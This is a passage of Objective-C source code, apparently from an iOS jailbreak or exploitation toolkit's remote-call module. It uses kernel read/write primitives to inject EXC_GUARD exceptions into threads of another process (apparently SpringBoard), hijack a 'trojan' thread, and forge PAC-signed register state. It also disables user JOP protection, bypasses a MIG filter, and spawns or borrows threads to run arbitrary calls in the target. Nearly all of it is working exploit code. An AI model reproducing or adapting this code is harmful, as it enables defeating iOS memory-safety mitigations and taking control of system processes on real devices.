    if (!firstThread || !is_kaddr_valid(firstThread)) {
        printf("[%s:%d] invalid first thread for process %s task=%#llx firstThread=%#llx\n",
               __FUNCTION__, __LINE__, process, g_RC_taskAddr, firstThread);
        remote_call_note_init_failure(RemoteCallInitFailureNoTargetThreads, targetPid);
        destroy_remote_call();
        return -1;
    }
    uint64_t currThread = firstThread;

    if (!rc_prepare_ios17_pac_bridge(selfThreadAddr, dummyThreadAddr, firstThread)) {
        remote_call_note_init_failure(RemoteCallInitFailureOther, targetPid);
        destroy_remote_call();
        return -1;
    }

    g_RC_trojanThreadAddr = 0;

    if (useMigFilterBypass)
        mig_bypass_resume();

    while (successThreadCount < targetInjectedThreadCount && validThreadCount < 5 && retryCount < 3) {
        uint64_t task = thread_get_task(currThread);
        if (!task) {
            if (!validThreadCount) {
                printf("[%s:%d] failed on getting first thread at all, resetting\n", __FUNCTION__, __LINE__);
                firstThread = retry_first_thread(useMigFilterBypass);
                currThread = firstThread;
                retryCount++;
                continue;
            } else {
                break;
            }
        }

        if (task == g_RC_taskAddr) {
            bool jopOk = terminus_is_active() ? rc_disable_user_jop(currThread) : true;
            if (!jopOk) {
                RC_DIAG("disable_user_jop failed on thread=0x%llx, skipping", (unsigned long long)currThread);
            } else if (!set_exception_port_on_thread(g_RC_firstExceptionPort, currThread, useMigFilterBypass)) {
                printf("[%s:%d] Set exception port on thread:0x%llx failed\n", __FUNCTION__, __LINE__, (unsigned long long)currThread);
                if (!validThreadCount) {
                    printf("[%s:%d] failed on first thread, resetting first thread and currThread\n", __FUNCTION__, __LINE__);
                    firstThread = retry_first_thread(useMigFilterBypass);
                    currThread = firstThread;
                    retryCount++;
                    continue;
                }
            } else {
                // Inject a EXC_GUARD exception on this thread
                if (!inject_guard_exception(currThread, guardCode)) {
                    printf("[%s:%d] Inject EXC_GUARD on thread:0x%llx failed, not injecting\n", __FUNCTION__, __LINE__, (unsigned long long)currThread);
                    if (!validThreadCount) {
                        printf("[%s:%d] failed on first thread, resetting first thread and currThread\n", __FUNCTION__, __LINE__);
                        firstThread = retry_first_thread(useMigFilterBypass);
                        currThread = firstThread;
                        retryCount++;
                        continue;
                    }
                } else {
                    if (!g_RC_trojanThreadAddr)
                        g_RC_trojanThreadAddr = currThread;
                    successThreadCount++;
                    [g_RC_threadList addObject:@(currThread)];
                    RC_DIAG("inject[%d] thread=0x%llx trojan=0x%llx%s",
                            successThreadCount,
                            (unsigned long long)currThread,
                            (unsigned long long)g_RC_trojanThreadAddr,
                            (currThread == g_RC_trojanThreadAddr) ? " (signer)" : "");
                }
            }
            validThreadCount++;
            if (successThreadCount >= targetInjectedThreadCount) {
                break;
            }
        } else if (task && !validThreadCount) {
            printf("[%s:%d] Got weird tro on first thread, resetting\n", __FUNCTION__, __LINE__);
            firstThread = retry_first_thread(useMigFilterBypass);
            currThread = firstThread;
            retryCount++;
            continue;
        }

        uint64_t next = kread64(currThread + off_thread_task_threads_next);
        if (!next) {
            if (!validThreadCount) {
                printf("[%s:%d] Got empty next thread. Retry\n", __FUNCTION__, __LINE__);
                firstThread = retry_first_thread(useMigFilterBypass);
                currThread = firstThread;
                retryCount++;
                continue;
            } else {
                printf("[%s:%d] Break because of empty next thread\n", __FUNCTION__, __LINE__);
                break;
            }
        }
        currThread = next;
    }

    if(useMigFilterBypass)
        mig_bypass_pause();

    RC_DEBUG("[%s:%d] Valid threads: %d\n", __FUNCTION__, __LINE__, validThreadCount);
    RC_DEBUG("[%s:%d] Injected threads: %d\n", __FUNCTION__, __LINE__, successThreadCount);

    if (g_RC_threadList.count == 0) {
        printf("[%s:%d] Exception injection failed. Aborting.\n", __FUNCTION__, __LINE__);
        remote_call_note_init_failure(RemoteCallInitFailureNoTargetThreads, targetPid);
        abandon_remote_call();
        return -1;
    }
    NSLog(@"[RemoteCall] EXC_GUARD injected on %lu thread(s) — waiting for trap.",
          (unsigned long)g_RC_threadList.count);

    ExceptionMessage exc;
    int firstExceptionTimeoutMS = g_RC_firstExceptionTimeoutMS > 0 ? g_RC_firstExceptionTimeoutMS : 120000;
    RC_DEBUG("[%s:%d] First exception wait timeout=%dms\n",
             __FUNCTION__, __LINE__, firstExceptionTimeoutMS);
    if(!wait_exception(firstExceptionPort, &exc, firstExceptionTimeoutMS, false)) {
        printf("[%s:%d] Failed to receive first exception within %dms\n",
               __FUNCTION__, __LINE__, firstExceptionTimeoutMS);
        for (NSNumber *thread in g_RC_threadList) {
            clear_guard_exception(thread.unsignedLongLongValue);
        }
        remote_call_note_init_failure(RemoteCallInitFailureFirstExceptionTimeout, targetPid);
        abandon_remote_call();
        return -1;
    }

    NSLog(@"[RemoteCall] Thread trapped — hijacking execution inside %s.", process);
    memcpy(&g_RC_originalState, &exc.threadState, sizeof(arm_thread_state64_internal));
    unsigned trappedMatches = 0;
    uint16_t opt0 = (g_RC_threadList.count > 0) ? thread_get_options(g_RC_threadList[0].unsignedLongLongValue) : 0;
    uint16_t opt1 = (g_RC_threadList.count > 1) ? thread_get_options(g_RC_threadList[1].unsignedLongLongValue) : 0;
    if (off_thread_options != 0) {
        uint64_t trappedAddr = 0;
        for (NSNumber *t in g_RC_threadList) {
            uint64_t addr = t.unsignedLongLongValue;
            if (thread_get_options(addr) & TH_IN_MACH_EXCEPTION_BIT) {
                trappedAddr = addr;
                trappedMatches++;
            }
        }
        if (trappedMatches == 1 && is_kaddr_valid(trappedAddr)) {
            g_RC_trojanThreadAddr = trappedAddr;
        }
    }
    RC_DIAG("trap1 process=%s firstThread=0x%llx trojan=0x%llx "
            "excPC=0x%llx excLR=0x%llx excSP=0x%llx flags=0x%x code=%llu/%llu exc=%u id=%d tm=%u opts=[0x%x,0x%x] injected=%lu",
            process,
            (unsigned long long)firstThread,
            (unsigned long long)g_RC_trojanThreadAddr,
            (unsigned long long)native_strip(exc.threadState.__pc),
            (unsigned long long)native_strip(exc.threadState.__lr),
            (unsigned long long)native_strip(exc.threadState.__sp),
            (unsigned)exc.threadState.__flags,
            (unsigned long long)exc.codeFirst,
            (unsigned long long)exc.codeSecond,
            (unsigned)exc.exception,
            (int)exc.Head.msgh_id,
            trappedMatches,
            (unsigned)opt0,
            (unsigned)opt1,
            (unsigned long)g_RC_threadList.count);
    for (NSUInteger ti = 0; ti < g_RC_threadList.count; ti++) {
        uint64_t t = g_RC_threadList[ti].unsignedLongLongValue;
        RC_DIAG("threadList[%lu]=0x%llx%s%s",
                (unsigned long)ti,
                (unsigned long long)t,
                (t == firstThread) ? " first" : "",
                (t == g_RC_trojanThreadAddr) ? " trojan" : "");
    }

    for (NSNumber *thread in g_RC_threadList) {
        clear_guard_exception(thread.unsignedLongLongValue);
    }
    RC_DEBUG("[%s:%d] Finish clearing EXC_GUARD from all other threads...\n", __FUNCTION__, __LINE__);

    ExceptionMessage exc2;
    int desiredTimeout = 1500;
    int drainHits = 0;
    while (wait_exception(firstExceptionPort, &exc2, desiredTimeout, false)) {
        drainHits++;
        RC_DIAG("pre-creator drain hit#%d PC=0x%llx LR=0x%llx",
                drainHits,
                (unsigned long long)native_strip(exc2.threadState.__pc),
                (unsigned long long)native_strip(exc2.threadState.__lr));
        for (NSNumber *t in g_RC_threadList) {
            rc_prepare_exception_reply(t.unsignedLongLongValue);
        }
        if (rc_thread_has_disabled_user_jop(g_RC_trojanThreadAddr)) {
            (void)rc_reply_original_state_kr(g_RC_trojanThreadAddr, &exc2, &exc2.threadState);
        } else {
            reply_with_state(&exc2, &exc2.threadState);
        }
    }
    RC_DIAG("pre-creator drain done hits=%d", drainHits);

    if (!g_RC_trojanThreadAddr && off_thread_options != 0) {
        uint64_t remainingAddr = 0;
        unsigned remainingMatches = 0;
        for (NSNumber *t in g_RC_threadList) {
            uint64_t addr = t.unsignedLongLongValue;
            if (thread_get_options(addr) & TH_IN_MACH_EXCEPTION_BIT) {
                remainingAddr = addr;
                remainingMatches++;
            }
        }
        if (remainingMatches == 1 && is_kaddr_valid(remainingAddr)) {
            g_RC_trojanThreadAddr = remainingAddr;
        }
    }
    if (!g_RC_trojanThreadAddr)
        g_RC_trojanThreadAddr = firstThread;

    if (!terminus_is_active() && off_thread_machine_flags != 0 && !pac_remote_oracle_ready()) {
        g_RC_trojanOrigFlags = kread32(g_RC_trojanThreadAddr + off_thread_machine_flags);
        g_RC_trojanOrigFlagsThread = g_RC_trojanThreadAddr;
        g_RC_trojanOrigFlagsValid = true;
        if (!rc_disable_user_jop(g_RC_trojanThreadAddr)) {
            g_RC_trojanOrigFlagsValid = false;
            g_RC_trojanOrigFlagsThread = 0;
            RC_FAIL_DIAG("disable_user_jop trapped failed");
            RC_DIAG("disable_user_jop failed on trapped thread=0x%llx — restoring unchanged",
                    (unsigned long long)g_RC_trojanThreadAddr);
            rc_prepare_exception_reply(g_RC_trojanThreadAddr);
            (void)reply_with_state_kr(&exc, &exc.threadState);
            g_RC_creatorParkAbortedUnchanged = true;
            remote_call_note_init_failure(RemoteCallInitFailureOther, targetPid);
            abandon_remote_call();
            return -1;
        }
    }

    uint64_t trojanUpcb = (is_kaddr_valid(g_RC_trojanThreadAddr) && off_thread_machine_upcb != 0)
        ? kread_ptr(g_RC_trojanThreadAddr + off_thread_machine_upcb) : 0;
    uint32_t upcbPcOff = (is_kaddr_valid(trojanUpcb) &&
                          native_strip(kread64(trojanUpcb + 0x108)) == native_strip(exc.threadState.__pc))
        ? 0x108u : off_arm_saved_state64_pc;
    uint64_t upcbPrePC = (is_kaddr_valid(trojanUpcb) && upcbPcOff != 0)
        ? native_strip(kread64(trojanUpcb + upcbPcOff)) : 0;

    arm_thread_state64_internal newState = exc.threadState;
    sign_state(g_RC_trojanThreadAddr, &newState, FAKE_PC_TROJAN_CREATOR, FAKE_LR_TROJAN_CREATOR);
    if (!rc_signed_state_valid(g_RC_trojanThreadAddr, &newState, FAKE_PC_TROJAN_CREATOR, FAKE_LR_TROJAN_CREATOR)) {
        RC_FAIL_DIAG("creator-park pac fail pc=0x%llx lr=0x%llx",
                     (unsigned long long)newState.__pc,
                     (unsigned long long)newState.__lr);
        RC_DIAG("creator-park remote_pac failed — restoring unchanged");
        (void)rc_reply_original_state_kr(g_RC_trojanThreadAddr, &exc, &exc.threadState);
        if (g_RC_trojanOrigFlagsValid && g_RC_trojanOrigFlagsThread == g_RC_trojanThreadAddr &&
            off_thread_machine_flags != 0) {
            kwrite32(g_RC_trojanThreadAddr + off_thread_machine_flags, g_RC_trojanOrigFlags);
            g_RC_trojanOrigFlagsValid = false;
            g_RC_trojanOrigFlagsThread = 0;
        }
        g_RC_creatorParkAbortedUnchanged = true;
        remote_call_note_init_failure(RemoteCallInitFailureOther, targetPid);
        abandon_remote_call();
        return -1;
    }
    RC_DIAG("creator-park signer=0x%llx signedPC=0x%llx signedLR=0x%llx flags=0x%x",
            (unsigned long long)g_RC_trojanThreadAddr,
            (unsigned long long)newState.__pc,
            (unsigned long long)newState.__lr,
            (unsigned)newState.__flags);
    rc_prepare_exception_reply(g_RC_trojanThreadAddr);
    kern_return_t parkKr = reply_with_state_kr(&exc, &newState);
    usleep(5000);
    uint64_t upcbPostPC = (is_kaddr_valid(trojanUpcb) && upcbPcOff != 0)
        ? native_strip(kread64(trojanUpcb + upcbPcOff)) : 0;
    uint16_t postOpts = (off_thread_options != 0) ? thread_get_options(g_RC_trojanThreadAddr) : 0;
    uint32_t postAst = (off_thread_ast != 0) ? kread32(g_RC_trojanThreadAddr + off_thread_ast) : 0;
    RC_DIAG("creator-reply kr=0x%x off=0x%x upcb=0x%llx->0x%llx opts=0x%x ast=0x%x",
            parkKr, upcbPcOff, (unsigned long long)upcbPrePC, (unsigned long long)upcbPostPC,
            (unsigned)postOpts, postAst);

    // Cyanide TaskRop/RemoteCall.m: after creator reply there is NO wait/repark.
    // The 1500ms loop above is the PRE-creator drain (same as Cyanide). Post-reply
    // wait+repark (e2ef173) → SB WATCHDOG at PC=0x101; wait+reply-same (43e15a4)
    // → SIGBUS PC=0x201. Next do_remote_call_temp("getpid") must consume the
    // 0x101 trap directly. Fail paths use fail_after_creator_park (restore).

    if (g_RC_originalThreadOnly) {
        g_RC_creatingExtraThread = false;
        g_RC_vmMap = task_get_vm_map(g_RC_taskAddr);
        g_RC_pid = (int)targetPid;
        g_RC_success = true;
        RC_DEBUG("[%s:%d] Original-thread-only RemoteCall ready; skipping synthetic pthread\n",
             __FUNCTION__, __LINE__);
        return 0;
    }

    // Fl0rk @ 0x100e61ff8..004 / 0x100e60544..0x100e64dc4:
    //   out = (SP & 0x7fffffffff) - 0x100
    //   signed = remote_pac(trojan, 0x301, 0)
    //   pthread_create_suspended_np(out, 0, signed, 0)
    // 34c8d33 still *out=0 after dropping entry cache. Prior malloc out also
    // remapped OUR writes but not create's. Split the fault:
    //   canary DEAD via remote_write, then SB-side memcpy bounce to heap
    //   (heap remap known-good) so we see what SB's MMU sees at out.
    uint64_t trapSP = (uint64_t)exc.threadState.__sp & 0x7fffffffffULL;
    uint64_t trojanMemTemp = trapSP - 0x100ULL;
    g_RC_vmMap = task_get_vm_map(g_RC_taskAddr);
    g_RC_success = true;
    RC_DIAG("Fl0rk out=SP-0x100: SP=0x%llx out=0x%llx vmMap=0x%llx",
            (unsigned long long)trapSP,
            (unsigned long long)trojanMemTemp,
            (unsigned long long)g_RC_vmMap);

    const bool jopDisabled = rc_thread_has_disabled_user_jop(g_RC_trojanThreadAddr);
    uint64_t remoteCrashSigned = jopDisabled
        ? FAKE_PC_TROJAN
        : remote_pac(g_RC_trojanThreadAddr, FAKE_PC_TROJAN, 0);
    RC_DIAG("start(%s)=0x%llx", jopDisabled ? "raw_0x301" : "pac_0x301",
            (unsigned long long)remoteCrashSigned);

    RC_DIAG("bootstrap getpid begin");
    uint64_t bootstrapPid = do_remote_call_temp(100, "getpid", 0, 0, 0, 0, 0, 0, 0, 0);
    RC_DIAG("bootstrap getpid done pid=%llu success=%d",
            (unsigned long long)bootstrapPid, (int)g_RC_success);
    if (!g_RC_success || bootstrapPid == 0) {
        RC_DIAG("bootstrap getpid FAILED");
        fail_after_creator_park(RemoteCallInitFailureBootstrapGetpid, targetPid);
        return -1;
    }

    // IPS 17.5.1: pthread_create(start=unsigned sleep) -> new SB thread hits
    // sleep@libsystem_c with PAC fail -> CODESIGNING Invalid Page / SIGKILL.
    // 480f679/54b6d33 used that only because pthread_* are stubs on iOS 26.
    // On pre-26, suspended_np + stripped shared-cache getpid works (756f983);
    // thread stays suspended until we park 0x301 and resume.
    // On iOS 26+, skip create+sleep (PAC bomb if not actually stub) and reuse
    // inject thread[1] / originalThreadOnly.
    const uint64_t kCanary = 0xDEADBEEFCAFEBABEULL;
    const bool ios26StubPthread = SYSTEM_VERSION_GREATER_THAN_OR_EQUAL_TO(@"26.0");
    uint64_t callThreadPort = 0;
    bool createdSuspended = false;
    uint64_t skippedUnresumedThreadAddr = 0;

    if (!ios26StubPthread && !g_RC_preferBorrowedCallThread) {
        // Park the synthetic thread by making FAKE_PC the *start routine*, the
        // way Cyanide and Fl0rk do it. The thread is created suspended, so the
        // kernel itself records PC=0x301 as creation-time state; the first thing
        // the thread does after thread_resume is fault at 0x301, which lands in
        // secondExceptionPort. Nothing written afterwards can perturb that.
        //
        // The fork instead used startRoutine = signed local getpid and then
        // overwrote the state with thread_set_state(). That park never took:
        // SB IPS 2026-09-26 06:21:04 shows thread_set_state returning kr=0 while
        // the resumed thread still ran getpid with sp=0 — neither the 0x301 PC
        // nor the borrowed SP landed, and the call thread then answered with an
        // all-zero state that we used to reply onto (SIGKILL, CODESIGNING
        // "Invalid Page"). Parking in creation-time state removes every
        // unproven step: the remote_write into SB heap, the malloc/free of the
        // state buffer, and the ARM_THREAD_STATE64 count semantics.
        uint64_t startRoutine = remoteCrashSigned;
        const char *startKind = jopDisabled ? "raw_0x301" : "pac_0x301";
        if (!startRoutine || startRoutine == (uint64_t)-1) {
            RC_DIAG("remote_pac(FAKE_PC_TROJAN) failed — cannot create call thread");
            fail_after_creator_park(RemoteCallInitFailurePthreadCreate, targetPid);
            return -1;
        }

        NSArray<NSNumber *> *threadsBefore = collect_all_task_threads(g_RC_taskAddr);

        RC_DIAG("pthread_create_suspended_np start=%s 0x%llx out=SP-0x100=0x%llx (immediate)",
                startKind, (unsigned long long)startRoutine,
                (unsigned long long)trojanMemTemp);

        uint64_t createResult = do_remote_call_temp(100, "pthread_create_suspended_np",
                                                    trojanMemTemp, 0, startRoutine, 0, 0, 0, 0, 0);
        if (!g_RC_success) {
            RC_FAIL_DIAG("pthread_create_suspended_np temp call failed (signed=0x%llx)",
                         (unsigned long long)startRoutine);
            fail_after_creator_park(RemoteCallInitFailurePthreadCreate, targetPid);
            return -1;
        }
        uint64_t pthreadAddr = 0;
        uint64_t newThreadAddr = 0;
        if (g_RC_success && createResult == 0) {
            uint64_t heapBounce = do_remote_call_temp(100, "malloc", 16, 0, 0, 0, 0, 0, 0, 0);
            if (!g_RC_success) {
                RC_FAIL_DIAG("post-pthread malloc failed");
                fail_after_creator_park(RemoteCallInitFailurePthreadCreate, targetPid);
                return -1;
            }
            if (g_RC_success && heapBounce) {
                // Zero via SB memset — no KRW write to bounce (avoids shmem poison).
                do_remote_call_temp(100, "memset", heapBounce, 0, 8, 0, 0, 0, 0, 0);
                if (g_RC_success) {
                    do_remote_call_temp(100, "memcpy", heapBounce, trojanMemTemp, 8, 0, 0, 0, 0, 0);
                }
                if (!g_RC_success) {
                    RC_FAIL_DIAG("post-pthread memcpy/memset failed");
                    fail_after_creator_park(RemoteCallInitFailurePthreadCreate, targetPid);
                    return -1;
                }
                clear_remote_shmem_cache();
                pthreadAddr = remote_read64(heapBounce);
                RC_DIAG("post-pthread out=0x%llx sb_via_bounce=0x%llx",
                        (unsigned long long)trojanMemTemp,
                        (unsigned long long)pthreadAddr);
                do_remote_call_temp(100, "free", heapBounce, 0, 0, 0, 0, 0, 0, 0);
                if (!g_RC_success) {
                    RC_FAIL_DIAG("post-pthread free failed");
                    fail_after_creator_park(RemoteCallInitFailurePthreadCreate, targetPid);
                    return -1;
                }
            } else {
                clear_remote_shmem_cache();
                pthreadAddr = remote_read64(trojanMemTemp);
                RC_DIAG("post-pthread bounce miss — raw remapped read=0x%llx",
                        (unsigned long long)pthreadAddr);
            }

            NSArray<NSNumber *> *threadsAfter = collect_all_task_threads(g_RC_taskAddr);
            for (NSNumber *n in threadsAfter) {
                if (![threadsBefore containsObject:n]) {
                    newThreadAddr = n.unsignedLongLongValue;
                    break;
                }
            }
            if (newThreadAddr && is_kaddr_valid(newThreadAddr)) {
                RC_DIAG("found synthetic thread kaddr=0x%llx (before=%lu after=%lu)",
                        (unsigned long long)newThreadAddr,
                        (unsigned long)threadsBefore.count,
                        (unsigned long)threadsAfter.count);
            }
        } else {
            RC_DIAG("pthread_create_suspended_np failed result=%llu success=%d — thread[1]",
                    (unsigned long long)createResult, (int)g_RC_success);
        }

        if (newThreadAddr && is_kaddr_valid(newThreadAddr)) {
            callThreadPort = task_find_port_for_thread(g_RC_taskAddr, newThreadAddr);
            RC_DIAG("synthetic thread 0x%llx port in SB space = 0x%llx",
                    (unsigned long long)newThreadAddr, (unsigned long long)callThreadPort);
            if (!callThreadPort && pthreadAddr && pthreadAddr != kCanary) {
                callThreadPort = do_remote_call_temp(100, "pthread_mach_thread_np", pthreadAddr, 0, 0, 0, 0, 0, 0, 0);
                if (!g_RC_success) {
                    RC_FAIL_DIAG("pthread_mach_thread_np on newThread failed");
                    fail_after_creator_park(RemoteCallInitFailureCallThread, targetPid);
                    return -1;
                }
            }
            if (callThreadPort) {
                g_RC_callThreadAddr = newThreadAddr;
                createdSuspended = true;
            } else {
                skippedUnresumedThreadAddr = newThreadAddr;
            }
        } else if (pthreadAddr && pthreadAddr != kCanary) {
            callThreadPort = do_remote_call_temp(100, "pthread_mach_thread_np", pthreadAddr, 0, 0, 0, 0, 0, 0, 0);
            RC_DEBUG("[%s:%d] callThreadPort: 0x%llx\n", __FUNCTION__, __LINE__, callThreadPort);
            if (!g_RC_success) {
                RC_FAIL_DIAG("pthread_mach_thread_np failed");
                fail_after_creator_park(RemoteCallInitFailureCallThread, targetPid);
                return -1;
            }
            if (g_RC_success && callThreadPort) {
                g_RC_callThreadAddr = task_get_ipc_port_kobject(g_RC_taskAddr, (mach_port_t)callThreadPort);
                if (is_kaddr_valid(g_RC_callThreadAddr)) {
                    createdSuspended = true;
                } else {
                    RC_FAIL_DIAG("synthetic kobject invalid port=0x%llx kobj=0x%llx",
                                 (unsigned long long)callThreadPort,
                                 (unsigned long long)g_RC_callThreadAddr);
                    RC_DIAG("synthetic kobject invalid — thread[1]");
                    callThreadPort = 0;
                }
            } else {
                callThreadPort = 0;
            }
        } else {
            RC_FAIL_DIAG("create miss r=%llu pt=0x%llx new=0x%llx",
                         (unsigned long long)createResult,
                         (unsigned long long)pthreadAddr,
                         (unsigned long long)newThreadAddr);
            RC_DIAG("create miss (bounce=0x%llx) — falling through to thread[1] reuse",
                    (unsigned long long)pthreadAddr);
        }
    } else {
        RC_DIAG("iOS26+ pthread stubs — skipping create; trying thread[1] reuse");
    }

    // Prefer a real suspended create when we have a SB-side pthread port.
    // Otherwise reuse inject thread[1]: SB usually has NO mach port name for
    // that kernel thread in its own ipc_space, so task_find_port_for_thread
    // returns 0 (log: reuse failed). Falling back to originalThreadOnly parks
    // MAIN at FAKE_LR → IPS SIGBUS PC=LR=0x201. Park via EXC_GUARD inject +
    // reply_with_state instead (same mechanism as creator trap; no port needed).
    bool parkedViaGuard = false;
    if (!callThreadPort && ios26StubPthread) {
        parkedViaGuard = rc_try_spawn_nsthread_call_thread(
            g_RC_taskAddr, secondExceptionPort, guardCode, useMigFilterBypass);
    }
    if (!callThreadPort && !parkedViaGuard && !g_RC_preferBorrowedCallThread) {
        if (g_RC_threadList.count < 2) {
            RC_FAIL_DIAG("no inject thread[1] (list=%lu)", (unsigned long)g_RC_threadList.count);
            RC_DIAG("no inject thread[1] — cannot build extra call thread");
            fail_after_creator_park(RemoteCallInitFailureCallThread, targetPid);
            return -1;
        }
        uint64_t thread2Addr = g_RC_threadList[1].unsignedLongLongValue;
        if (!is_kaddr_valid(thread2Addr) || thread2Addr == g_RC_trojanThreadAddr) {
            RC_FAIL_DIAG("thread[1] invalid/same addr=0x%llx trojan=0x%llx",
                         (unsigned long long)thread2Addr,
                         (unsigned long long)g_RC_trojanThreadAddr);
            RC_DIAG("thread[1] invalid/same-as-signer addr=0x%llx trojan=0x%llx",
                    (unsigned long long)thread2Addr,
                    (unsigned long long)g_RC_trojanThreadAddr);
            fail_after_creator_park(RemoteCallInitFailureCallThread, targetPid);
            return -1;
        }
        g_RC_callThreadAddr = thread2Addr;
        callThreadPort = (ios26StubPthread && terminus_is_active())
            ? 0
            : task_find_port_for_thread(g_RC_taskAddr, thread2Addr);
        RC_DIAG("thread[1] reuse addr=0x%llx port=0x%llx (0=use TRO-swap park)",
                (unsigned long long)thread2Addr, (unsigned long long)callThreadPort);

        if (callThreadPort) {
            uint64_t suspendRet = do_remote_call_temp(100, "thread_suspend", callThreadPort, 0, 0, 0, 0, 0, 0, 0);
            RC_DIAG("thread_suspend reused port=0x%llx ret=%llu",
                    (unsigned long long)callThreadPort, (unsigned long long)suspendRet);
            if (!g_RC_success || suspendRet != 0) {
                RC_DIAG("thread_suspend failed — falling back to TRO-swap park");
                callThreadPort = 0;
            }
        }
    }

    if (parkedViaGuard) {
        // Synthetic NSThread is already created and parked on FAKE_PC_TROJAN.
    } else if (callThreadPort && createdSuspended) {
        if (useMigFilterBypass)
            mig_bypass_resume();

        rc_disable_user_jop(g_RC_callThreadAddr);
        if (!set_exception_port_on_thread(secondExceptionPort, g_RC_callThreadAddr, useMigFilterBypass)) {
            printf("[%s:%d] Failed set exc port on new thread, retrying...\n", __FUNCTION__, __LINE__);
            if (g_RC_dummyThread) pthread_cancel(g_RC_dummyThread);
            if (MACH_PORT_VALID(g_RC_dummyThreadMach)) {
                mach_port_deallocate(mach_task_self_, g_RC_dummyThreadMach);
            }
            pthread_create_suspended_np(&dummyThread, NULL, (void *(*)(void *))dummyFunc, NULL);
            g_RC_dummyThread = dummyThread;
            g_RC_dummyThreadMach = pthread_mach_thread_np(dummyThread);
            g_RC_dummyThreadAddr = task_get_ipc_port_kobject(selfTask, g_RC_dummyThreadMach);
            g_RC_dummyThreadTro  = kread64(g_RC_dummyThreadAddr + off_thread_t_tro);
            sleep(1);
            if (!set_exception_port_on_thread(secondExceptionPort, g_RC_callThreadAddr, useMigFilterBypass)) {
                if (useMigFilterBypass)
                    mig_bypass_pause();
                RC_FAIL_DIAG("set_exc_port on synthetic 0x%llx failed (tro=%llx)",
                             (unsigned long long)g_RC_callThreadAddr,
                             (unsigned long long)thread_get_t_tro(g_RC_callThreadAddr));
                RC_DIAG("set exc port on synthetic thread failed after retry");
                fail_after_creator_park(RemoteCallInitFailureCallThread, targetPid);
                return -1;
            }
        }

        if (useMigFilterBypass)
            mig_bypass_pause();

        RC_DIAG("resuming synthetic call thread (creation-time PC=0x%llx)",
                (unsigned long long)remoteCrashSigned);
        uint64_t ret = do_remote_call_temp(100, "thread_resume", callThreadPort, 0, 0, 0, 0, 0, 0, 0);
        if (ret != 0) {
            RC_FAIL_DIAG("thread_resume synthetic ret=%llu", (unsigned long long)ret);
            RC_DIAG("thread_resume synthetic failed ret=%llu (no originalThreadOnly fallback)",
                    (unsigned long long)ret);
            fail_after_creator_park(RemoteCallInitFailureThreadResume, targetPid);
            return -1;
        }
        g_RC_borrowedCallThread = false;
    } else {
        // Park an active non-signer thread via EXC_GUARD on secondExceptionPort,
        // avoiding TRO-swap on thread_suspend/set_state/resume (which only operate
        // on thread_t, not t_tro).
        NSMutableArray<NSNumber *> *candidates = [NSMutableArray new];
        NSArray<NSNumber *> *allThreads = collect_all_task_threads(g_RC_taskAddr);
        NSUInteger tailWorkers = 0;
        for (NSNumber *n in [allThreads reverseObjectEnumerator]) {
            if (tailWorkers >= 6) break;
            uint64_t a = n.unsignedLongLongValue;
            if (is_kaddr_valid(a) && a != g_RC_trojanThreadAddr && a != firstThread &&
                a != skippedUnresumedThreadAddr &&
                ![g_RC_threadList containsObject:n] && ![candidates containsObject:n]) {
                [candidates addObject:n];
                tailWorkers++;
            }
        }
        for (NSNumber *n in g_RC_threadList) {
            uint64_t a = n.unsignedLongLongValue;
            if (is_kaddr_valid(a) && a != g_RC_trojanThreadAddr && a != firstThread &&
                a != skippedUnresumedThreadAddr &&
                ![candidates containsObject:n]) {
                [candidates addObject:n];
            }
        }
        for (NSNumber *n in [allThreads reverseObjectEnumerator]) {
            uint64_t a = n.unsignedLongLongValue;
            if (is_kaddr_valid(a) && a != g_RC_trojanThreadAddr && a != firstThread &&
                a != skippedUnresumedThreadAddr &&
                ![g_RC_threadList containsObject:n] && ![candidates containsObject:n]) {
                [candidates addObject:n];
            }
        }
        // Never borrow firstThread (host compositor main thread): parking it at
        // FAKE_PC_TROJAN freezes UI runloop and app launch transitions.

        if (useMigFilterBypass)
            mig_bypass_resume();

        bool parkedBorrowed = false;
        NSUInteger maxTry = candidates.count < 20 ? candidates.count : 20;
        const uint64_t borrowStartUS = rc_now_us();
        for (NSUInteger ci = 0; ci < maxTry; ci++) {
            if (ci > 0 && (rc_now_us() - borrowStartUS) > 6000000ULL) {
                RC_FAIL_DIAG("borrowed-park time budget after %lu/%lu",
                             (unsigned long)ci, (unsigned long)maxTry);
                break;
            }
            uint64_t cand = candidates[ci].unsignedLongLongValue;
            if (thread_get_task(cand) != g_RC_taskAddr) continue;

            if (!set_exception_port_on_thread(secondExceptionPort, cand, useMigFilterBypass)) {
                RC_DIAG("borrowed-park[%lu] thread=0x%llx set_exc_port failed",
                        (unsigned long)ci, (unsigned long long)cand);
                continue;
            }
            if (!inject_guard_exception(cand, guardCode)) {
                RC_DIAG("borrowed-park[%lu] thread=0x%llx inject_guard failed",
                        (unsigned long)ci, (unsigned long long)cand);
                continue;
            }

            ExceptionMessage callExc = {0};
            const int waitMS = (ci < tailWorkers) ? 90 : 180;
            if (!wait_exception(secondExceptionPort, &callExc, waitMS, false)) {
                clear_guard_exception(cand);
                // Reap any boundary trap and return unchanged so candidate isn't wedged.
                ExceptionMessage late = {0};
                while (wait_exception(secondExceptionPort, &late, 20, false)) {
                    rc_prepare_exception_reply(cand);
                    reply_with_state(&late, &late.threadState);
                }
                RC_DIAG("borrowed-park[%lu] thread=0x%llx idle/timeout",
                        (unsigned long)ci, (unsigned long long)cand);
                continue;
            }

            clear_guard_exception(cand);
            if (!exception_state_is_sane(&callExc)) {
                RC_DIAG("borrowed-park[%lu] thread=0x%llx insane state, skipping",
                        (unsigned long)ci, (unsigned long long)cand);
                continue;
            }
            g_RC_borrowedCandOrigFlagsValid = false;
            g_RC_borrowedCandOrigFlagsThread = 0;
            if (!terminus_is_active() && off_thread_machine_flags != 0) {
                g_RC_borrowedCandOrigFlags = kread32(cand + off_thread_machine_flags);
                g_RC_borrowedCandOrigFlagsThread = cand;
                g_RC_borrowedCandOrigFlagsValid = true;
            }
            if (!rc_disable_user_jop(cand)) {
                g_RC_borrowedCandOrigFlagsValid = false;
                g_RC_borrowedCandOrigFlagsThread = 0;
                rc_prepare_exception_reply(cand);
                reply_with_state(&callExc, &callExc.threadState);
                RC_DIAG("borrowed-park[%lu] thread=0x%llx disable_user_jop failed",
                        (unsigned long)ci, (unsigned long long)cand);
                continue;
            }

            g_RC_callOriginalState = callExc.threadState;
            g_RC_borrowedCallThread = true;
            g_RC_callThreadAddr = cand;

            arm_thread_state64_internal park = callExc.threadState;
            uint64_t parkSigner = rc_thread_has_disabled_user_jop(cand)
                ? cand
                : g_RC_trojanThreadAddr;
